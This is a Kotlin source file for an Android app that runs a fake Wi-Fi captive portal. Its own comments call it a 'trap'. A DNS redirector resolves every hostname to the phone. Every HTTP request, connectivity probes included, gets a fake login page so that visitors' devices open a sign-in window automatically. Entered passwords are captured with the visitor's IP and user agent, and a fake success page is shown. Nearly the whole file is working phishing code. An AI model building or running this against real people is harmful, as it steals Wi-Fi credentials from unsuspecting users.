package com.wifish.recorder.engine

import android.util.Log
import com.wifish.recorder.model.PortalPageConfig
import java.io.BufferedInputStream
import java.io.ByteArrayOutputStream
import java.io.OutputStream
import java.net.DatagramPacket
import java.net.DatagramSocket
import java.net.InetAddress
import java.net.ServerSocket
import java.net.InetSocketAddress
import java.net.Socket
import java.net.URLDecoder
import java.nio.charset.StandardCharsets
import java.util.Locale
import java.util.concurrent.Executors
import java.util.concurrent.atomic.AtomicBoolean
import kotlin.concurrent.thread

/**
 * Standard Captive Portal Detection server.
 *
 * How the trap works (same technique Android itself uses for hotel/café Wi-Fi):
 * 1. A UDP DNS redirector answers every DNS query with this phone's hotspot IP,
 *    so ANY hostname the client looks up resolves back to us.
 * 2. Every HTTP request - the OS connectivity probes
 *    (`connectivitycheck.gstatic.com/generate_204`,
 *    `connectivitycheck.android.com/generate_204`, `/hotspot-detect.html`,
 *    `/ncsi.txt`, …) and any other URL - is answered DIRECTLY with the fake
 *    portal page (HTTP 200 instead of the 204 the probe expects). That is
 *    what makes phones pop their "Sign in to Wi-Fi" browser automatically
 *    at the probe URL, which then loads this very page. The visitor never
 *    needs to know or type any address.
 * 3. The page asks for a password. On submit, the entered password is handed
 *    to [onPasswordCaptured] synchronously (stored + shown in the app instantly)
 *    and the client sees the fake success page.
 *
 * Page content comes from [pageConfigProvider] on every request, so edits in
 * the app apply to the live page immediately.
 */
class CaptivePortalServer(
    private val pageConfigProvider: () -> PortalPageConfig,
    private val ssidProvider: () -> String,
    private val answerIpProvider: () -> String,
    private val onPasswordCaptured: (password: String, ip: String, userAgent: String) -> Unit,
    private val onEvent: (String) -> Unit = {}
) {

    companion object {
        private const val TAG = "CaptivePortalServer"

        private val PROBE_PATHS = setOf(
            "/generate_204", "/gen_204", "/hotspot-detect.html",
            "/library/test/success.html", "/ncsi.txt", "/connecttest.txt",
            "/canonical.html", "/success.txt", "/redirect",
            "/connectivitycheck.html", "/check-network-status"
        )

        fun isProbePath(path: String): Boolean {
            val clean = path.lowercase(Locale.US).trimEnd('/')
            return PROBE_PATHS.any { it.trimEnd('/') == clean }
        }

        fun parseFormUrlEncoded(encoded: String): Map<String, String> {
            if (encoded.isBlank()) return emptyMap()
            val result = mutableMapOf<String, String>()
            encoded.split("&").forEach { pair ->
                if (pair.isBlank()) return@forEach
                val eq = pair.indexOf('=')
                if (eq >= 0) {
                    result[urlDecode(pair.substring(0, eq)).trim().lowercase(Locale.US)] =
                        urlDecode(pair.substring(eq + 1))
                } else {
                    result[urlDecode(pair).trim().lowercase(Locale.US)] = ""
                }
            }
            return result
        }

        private fun urlDecode(value: String): String = try {
            URLDecoder.decode(value, StandardCharsets.UTF_8.name())
        } catch (_: Exception) {
            value
        }

        fun constantTimeEquals(a: String, b: String): Boolean {
            val aBytes = a.toByteArray(StandardCharsets.UTF_8)
            val bBytes = b.toByteArray(StandardCharsets.UTF_8)
            var diff = aBytes.size xor bBytes.size
            val maxLen = maxOf(aBytes.size, bBytes.size)
            for (i in 0 until maxLen) {
                val ab = if (i < aBytes.size) aBytes[i].toInt() else 0
                val bb = if (i < bBytes.size) bBytes[i].toInt() else 0
                diff = diff or (ab xor bb)
            }
            return diff == 0
        }

        /**
         * Builds a DNS response to [query]: A questions are answered with
         * [ipv4]; every other qtype gets a NOERROR/NODATA response (ancount 0)
         * so dual-stack resolvers fall back to A instead of discarding a
         * wrong-type answer. Internal for unit tests.
         */
        internal fun buildDnsResponse(query: ByteArray, length: Int, ipv4: ByteArray): ByteArray? {
            if (length < 12 || ipv4.size != 4) return null
            val qEnd = findQuestionEnd(query, length) ?: return null
            val qtype = ((query[qEnd - 4].toInt() and 0xFF) shl 8) or (query[qEnd - 3].toInt() and 0xFF)
            val answerCount = if (qtype == 1) 1 else 0
            val resp = ByteArray(qEnd + if (answerCount == 1) 16 else 0)
            resp[0] = query[0]; resp[1] = query[1]
            resp[2] = 0x81.toByte(); resp[3] = 0x80.toByte()
            resp[4] = 0; resp[5] = 1
            resp[6] = 0; resp[7] = answerCount.toByte()
            resp[8] = 0; resp[9] = 0
            resp[10] = 0; resp[11] = 0
            System.arraycopy(query, 12, resp, 12, qEnd - 12)
            if (answerCount == 1) {
                val a = qEnd
                resp[a] = 0xC0.toByte(); resp[a + 1] = 0x0C
                resp[a + 2] = 0x00; resp[a + 3] = 0x01
                resp[a + 4] = 0x00; resp[a + 5] = 0x01
                resp[a + 6] = 0x00; resp[a + 7] = 0x00; resp[a + 8] = 0x00; resp[a + 9] = 30
                resp[a + 10] = 0x00; resp[a + 11] = 0x04
                resp[a + 12] = ipv4[0]; resp[a + 13] = ipv4[1]; resp[a + 14] = ipv4[2]; resp[a + 15] = ipv4[3]
            }
            return resp
        }

        internal fun findQuestionEnd(buf: ByteArray, length: Int): Int? {
            var idx = 12
            while (idx < length) {
                val labelLen = buf[idx].toInt() and 0xFF
                if (labelLen == 0) {
                    idx += 1
                    return if (idx + 4 <= length) idx + 4 else null
                }
                if ((labelLen and 0xC0) != 0) return null
                idx += labelLen + 1
            }
            return null
        }
    }

    private val running = AtomicBoolean(false)
    private var serverSocket: ServerSocket? = null
    private var extraSocket: ServerSocket? = null
    private val dnsSockets = mutableListOf<DatagramSocket>()
    private var cachedAnswerIp: String = ""
    private var cachedAnswerAtMs: Long = 0L
    private var boundHttpPort: Int = -1

    /** Last UDP/53 bind failure (verbatim exception), shown in diagnostics. */
    @Volatile
    var dnsBindError: String = ""

    /** Last TCP/80 bind failure (verbatim exception), shown in diagnostics. */
    @Volatile
    var http80Error: String = ""

    val httpPort: Int get() = boundHttpPort

    /** All UDP ports the DNS redirector is actually listening on. */
    val dnsBoundPorts: List<Int>
        get() = synchronized(dnsSockets) { dnsSockets.map { it.localPort } }

    val dnsPort: Int
        get() = when {
            53 in dnsBoundPorts -> 53
            dnsBoundPorts.isNotEmpty() -> dnsBoundPorts.first()
            else -> -1
        }

    /** True when listening directly on the standard DNS port 53. */
    val dnsDirectActive: Boolean get() = 53 in dnsBoundPorts

    /** True when the unprivileged redirect listener (8053) is up. */
    val dnsRedirectListenerActive: Boolean get() = 8053 in dnsBoundPorts

    val port80Active: Boolean get() = extraSocket != null
    val isRunning: Boolean get() = running.get()

    /**
     * Binds the HTTP portal (trying [preferredHttpPort], then 8080, then an
     * ephemeral port) and, when [enableDns] is set, the UDP-53 DNS redirector.
     * Returns the bound HTTP port, or -1 on failure.
     */
    fun start(
        preferredHttpPort: Int = 80,
        enableDns: Boolean = true,
        enablePort80Retry: Boolean = true,
        dnsPorts: List<Int> = listOf(53, 8053)
    ): Int {
        if (running.get()) return boundHttpPort

        fun tryBind(port: Int): ServerSocket? = try {
            val ss = ServerSocket()
            ss.reuseAddress = true
            ss.bind(InetSocketAddress(port.coerceIn(80, 65535)), 32)
            ss
        } catch (e: Exception) {
            if (port == 80) {
                http80Error = "bind TCP 80 failed: ${e.message ?: e.javaClass.simpleName}"
            }
            null
        }

        val primary = tryBind(preferredHttpPort)
            ?: tryBind(8080)
            ?: try {
                ServerSocket(0, 32)
            } catch (_: Exception) {
                return -1
            }
        serverSocket = primary
        boundHttpPort = primary.localPort
        running.set(true)

        val pool = Executors.newCachedThreadPool { r ->
            Thread(r, "wifish-portal-client").apply { isDaemon = true }
        }

        fun serve(sock: ServerSocket) {
            thread(name = "wifish-portal-http", isDaemon = true) {
                while (running.get()) {
                    try {
                        val client = sock.accept()
                        pool.execute { handleClient(client) }
                    } catch (e: Exception) {
                        if (running.get()) Log.w(TAG, "accept failed: ${e.message}")
                    }
                }
            }
        }
        serve(primary)

        // Opportunistic listener on port 80: OS connectivity probes always use
        // port 80, so serve there too even when the primary bind fell back.
        // Retried in the background in case the bind only fails transiently
        // (e.g. the AP address/interface is still coming up at start time).
        if (boundHttpPort != 80 && enablePort80Retry) {
            thread(name = "wifish-portal-http80", isDaemon = true) {
                var tries = 0
                while (running.get() && extraSocket == null && tries < 30) {
                    tries++
                    val extra = tryBind(80)
                    if (extra != null) {
                        extraSocket = extra
                        serve(extra)
                        onEvent("Portal listener on port 80 active (connectivity probes)")
                        break
                    }
                    try {
                        Thread.sleep(3000)
                    } catch (_: InterruptedException) {
                        break
                    }
                }
            }
        }

        if (enableDns) startDnsRedirector(dnsPorts)
        onEvent("Portal HTTP listening on port $boundHttpPort (DNS ports: ${dnsBoundPorts.joinToString().ifBlank { "off" }})")
        return boundHttpPort
    }

    fun stop() {
        running.set(false)
        try { serverSocket?.close() } catch (_: Exception) {}
        try { extraSocket?.close() } catch (_: Exception) {}
        synchronized(dnsSockets) {
            dnsSockets.forEach { try { it.close() } catch (_: Exception) {} }
            dnsSockets.clear()
        }
        serverSocket = null
        extraSocket = null
        boundHttpPort = -1
    }

    // ------------------------------------------------------------------ HTTP

    private data class HttpRequest(
        val method: String,
        val path: String,
        val headers: Map<String, String>,
        val body: String
    )

    private fun handleClient(socket: Socket) {
        socket.use { sock ->
            try {
                sock.soTimeout = 5000
                val remoteIp = sock.inetAddress?.hostAddress?.removePrefix("/").orEmpty()
                val raw = readRequest(BufferedInputStream(sock.getInputStream()))
                val req = parseRequest(raw) ?: return
                val cfg = pageConfigProvider()
                val ssid = ssidProvider()
                val out = sock.getOutputStream()

                if (req.method == "POST" && req.path.equals("/login", ignoreCase = true)) {
                    val form = parseFormUrlEncoded(req.body)
                    val entered = form["password"] ?: form["pass"] ?: form["passphrase"] ?: ""
                    val userAgent = req.headers["user-agent"].orEmpty()
                    // Capture FIRST, synchronously: the app displays it instantly.
                    onPasswordCaptured(entered, remoteIp, userAgent)
                    val expected = cfg.accessPassword
                    if (expected.isBlank() || constantTimeEquals(entered, expected)) {
                        writeResponse(out, 200, "OK", PortalPageHtml.buildSuccessPage(cfg, ssid))
                    } else {
                        writeResponse(
                            out, 200, "OK",
                            PortalPageHtml.buildLoginPage(cfg, ssid, "Incorrect password. Please try again.")
                        )
                    }
                    return
                }

                if (isProbePath(req.path)) {
                    onEvent("Connectivity probe ${req.path} from $remoteIp -> serving portal page")
                }

                // Catch-all: EVERY other request (probes included) directly gets
                // the fake portal page with HTTP 200. Serving it outright - rather
                // than redirecting - is what makes phones auto-open their sign-in
                // browser: Android sees a non-204 answer to its
                // connectivitycheck.../generate_204 probe and launches the captive
                // portal WebView at that URL, which loads this very page (Apple,
                // Windows and Firefox behave the same way with their probes).
                // No redirect hop, no dependence on the Host header, and the
                // visitor never needs to know or type any address.
                writeResponse(out, 200, "OK", PortalPageHtml.buildLoginPage(cfg, ssid))
            } catch (e: Exception) {
                Log.w(TAG, "client handling failed: ${e.message}")
            }
        }
    }

    private fun readRequest(input: BufferedInputStream): String {
        val out = ByteArrayOutputStream()
        val buf = ByteArray(2048)
        var total = 0
        var headerEnd = -1
        var contentLength = 0
        while (total < 32768) {
            val n = try {
                input.read(buf)
            } catch (_: Exception) {
                -1
            }
            if (n <= 0) break
            out.write(buf, 0, n)
            total += n
            val text = String(out.toByteArray(), StandardCharsets.UTF_8)
            if (headerEnd < 0) {
                val idx = text.indexOf("\r\n\r\n")
                if (idx >= 0) {
                    headerEnd = idx + 4
                    val m = Regex("content-length:\\s*(\\d+)", RegexOption.IGNORE_CASE).find(text)
                    contentLength = m?.groupValues?.get(1)?.toIntOrNull() ?: 0
                } else if (total >= 4096) {
                    break
                }
            }
            if (headerEnd >= 0 && total >= headerEnd + contentLength) break
        }
        return String(out.toByteArray(), StandardCharsets.UTF_8)
    }

    private fun parseRequest(raw: String): HttpRequest? {
        if (raw.isBlank()) return null
        val sep = raw.indexOf("\r\n\r\n").let { if (it >= 0) it else raw.indexOf("\n\n") }
        val head = if (sep >= 0) raw.substring(0, sep) else raw
        val body = if (sep >= 0) {
            val skip = if (raw.substring(sep).startsWith("\r\n\r\n")) 4 else 2
            raw.substring(sep + skip)
        } else ""

        val lines = head.split(Regex("\\r?\\n"))
        val parts = lines.firstOrNull()?.trim()?.split(" ") ?: return null
        if (parts.size < 2) return null
        val method = parts[0].uppercase(Locale.US)
        val target = parts[1]
        val path = target.substringBefore("?")

        val headers = mutableMapOf<String, String>()
        for (i in 1 until lines.size) {
            val line = lines[i]
            val colon = line.indexOf(':')
            if (colon > 0) {
                headers[line.substring(0, colon).trim().lowercase(Locale.US)] =
                    line.substring(colon + 1).trim()
            }
        }
        return HttpRequest(method, path, headers, body)
    }

    private fun writeResponse(out: OutputStream, code: Int, text: String, body: String) {
        val bytes = body.toByteArray(StandardCharsets.UTF_8)
        val headers = "HTTP/1.1 $code $text\r\n" +
            "Content-Type: text/html; charset=utf-8\r\n" +
            "Content-Length: ${bytes.size}\r\n" +
            "Cache-Control: no-store, no-cache, must-revalidate\r\n" +
            "Connection: close\r\n\r\n"
        out.write(headers.toByteArray(StandardCharsets.UTF_8))
        out.write(bytes)
        out.flush()
    }

    // ------------------------------------------------------------------ DNS

    private fun startDnsRedirector(dnsPorts: List<Int>) {
        thread(name = "wifish-portal-dns", isDaemon = true) {
            // Unprivileged ports first (e.g. 8053, the root-redirect target):
            // these can always be bound by a normal app.
            for (port in dnsPorts.filter { it != 53 }) {
                val (sock, err) = tryUdpBind(null, port, reuse = false)
                if (sock != null) {
                    registerDnsSocket(sock)
                    onEvent("DNS redirect listener on UDP $port (root redirect target)")
                } else if (dnsBindError.isBlank()) {
                    dnsBindError = err
                }
            }

            if (53 !in dnsPorts) return@thread

            // Direct UDP 53: stock Android reserves ports <1024 for system
            // apps, so this fails with "Permission denied" on most phones
            // (only kernels with ip_unprivileged_port_start=0 allow it) and
            // the hotspot's own DNS (dnsmasq/netd) may already hold 53.
            // Try every reasonable bind variant, record the exact error for
            // diagnostics, and keep retrying while the AP comes up. The
            // root-redirect listener above is the reliable path.
            var attempts = 0
            while (running.get() && !dnsDirectActive && attempts < 30) {
                attempts++
                val ip = answerIpProvider().takeIf { it.isNotBlank() }
                val candidates = mutableListOf<Pair<String?, Boolean>>()
                if (ip != null) {
                    candidates += ip to true
                    candidates += ip to false
                }
                candidates += null to true
                candidates += null to false

                var sock: DatagramSocket? = null
                var firstError = ""
                for ((addr, reuse) in candidates) {
                    val (s, err) = tryUdpBind(addr, 53, reuse)
                    if (s != null) {
                        sock = s
                        break
                    }
                    if (firstError.isBlank()) firstError = err
                }
                if (sock != null) {
                    dnsBindError = ""
                    registerDnsSocket(sock)
                    onEvent(
                        "DNS redirector listening on UDP 53" +
                            if (ip != null) " (bound to $ip)" else ""
                    )
                    return@thread
                }
                dnsBindError = firstError
                try {
                    Thread.sleep(2000)
                } catch (_: InterruptedException) {
                    break
                }
            }
            if (running.get() && !dnsDirectActive) {
                Log.w(TAG, "DNS redirector could not bind UDP 53: $dnsBindError")
                onEvent("DNS redirector OFF on UDP 53 ($dnsBindError)")
            }
        }
    }

    private fun tryUdpBind(addressIp: String?, port: Int, reuse: Boolean): Pair<DatagramSocket?, String> {
        return try {
            val sock = DatagramSocket(null)
            sock.reuseAddress = reuse
            if (addressIp != null) {
                sock.bind(InetSocketAddress(InetAddress.getByName(addressIp), port))
            } else {
                sock.bind(InetSocketAddress(port))
            }
            sock to ""
        } catch (e: Exception) {
            val where = addressIp ?: "0.0.0.0"
            null to "bind UDP $where:$port${if (reuse) " (reuse)" else ""} failed: ${e.message ?: e.javaClass.simpleName}"
        }
    }

    private fun registerDnsSocket(sock: DatagramSocket) {
        synchronized(dnsSockets) { dnsSockets += sock }
        thread(name = "wifish-portal-dns-${sock.localPort}", isDaemon = true) {
            serveDnsLoop(sock)
        }
    }

    private fun serveDnsLoop(sock: DatagramSocket) {
        val buffer = ByteArray(512)
        while (running.get()) {
            try {
                val packet = DatagramPacket(buffer, buffer.size)
                sock.receive(packet)
                // Re-resolve the answer IP per query (1s cache): an address
                // captured at startup can be stale or the uplink address.
                val answerBytes = currentAnswerBytes() ?: continue
                val response = buildDnsResponse(packet.data, packet.length, answerBytes)
                if (response != null) {
                    sock.send(DatagramPacket(response, response.size, packet.address, packet.port))
                }
            } catch (_: Exception) {
                if (!running.get()) break
            }
        }
    }

    private fun currentAnswerBytes(): ByteArray? {
        val now = System.currentTimeMillis()
        if (now - cachedAnswerAtMs > 1000L || cachedAnswerIp.isBlank()) {
            answerIpProvider().takeIf { it.isNotBlank() }?.let { cachedAnswerIp = it }
            cachedAnswerAtMs = now
        }
        val ip = cachedAnswerIp.ifBlank { return null }
        return try {
            InetAddress.getByName(ip).address.takeIf { it.size == 4 }
        } catch (_: Exception) {
            null
        }
    }

    // DNS response building (buildDnsResponse / findQuestionEnd) lives in the
    // companion object so it can be unit-tested directly.
}
